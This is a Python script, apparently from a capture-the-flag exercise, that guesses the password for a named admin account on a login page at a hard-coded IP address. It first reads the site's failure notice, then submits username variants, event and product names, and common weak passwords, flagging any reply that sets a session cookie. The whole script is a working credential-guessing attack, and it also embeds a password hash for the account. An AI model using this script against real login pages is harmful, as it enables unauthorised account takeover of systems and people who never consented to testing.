# -*- coding: utf-8 -*-
"""Login: exact failure notice + username-as-password + candidate sweep."""
import re, time, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"


def req(method, path, tries=3, **kw):
    last = None
    for i in range(tries):
        try:
            kw.setdefault("timeout", 25)
            kw.setdefault("allow_redirects", False)
            h = dict(UA)
            h.update(kw.pop("headers", {}) or {})
            return requests.request(method, BASE + path, headers=h, **kw)
        except Exception as e:
            last = e
            time.sleep(0.8 * (i + 1))
    raise last


print("=== failure notice HTML")
r = req("POST", "/login", data={"user_login": USER, "user_pass": "definitely_wrong_pw_zzz"})
print("status", r.status_code, "len", len(r.text))
for m in re.finditer(r'<p class="notice[^"]*">(.*?)</p>', r.text, re.S):
    print("NOTICE:", repr(m.group(1)))
for m in re.finditer(r"notice[^>]*>([^<]{0,200})", r.text):
    print("raw:", repr(m.group(1)))
print("Set-Cookie:", r.headers.get("Set-Cookie"), "Location:", r.headers.get("Location"))

print()
print("=== success-page fingerprint (baseline login page)")
r0 = req("GET", "/login")
print("GET len", len(r0.text))

print()
print("=== username-as-password family")
cands = [USER, "7f59bf", "adm", "adm_7f59bf!", "Adm_7f59bf", USER.upper(),
         "isctf", "ISCTF", "isctf2026", "ISCTF2026", "blueshark", "BLUESHARK",
         "kivvs", "litepress2026", "LitePress2026", "litepress1.4.2",
         "admin888", "administrator", "root", "toor", "qwerty", "111111",
         "abc123", "letmein", "welcome", "changeme", "P@ssw0rd", "passw0rd"]
for p in cands:
    try:
        r = req("POST", "/login", data={"user_login": USER, "user_pass": p})
        sc = r.headers.get("Set-Cookie")
        note = ""
        m = re.search(r'<p class="notice[^"]*">(.*?)</p>', r.text, re.S)
        if m:
            note = " ".join(m.group(1).split())[:60]
        flag = "  <<< COOKIE" if sc else ""
        print("%-22s %s len=%-6d %s%s" % (p, r.status_code, len(r.text), note, flag))
    except Exception as e:
        print("%-22s EXC %s" % (p, e))
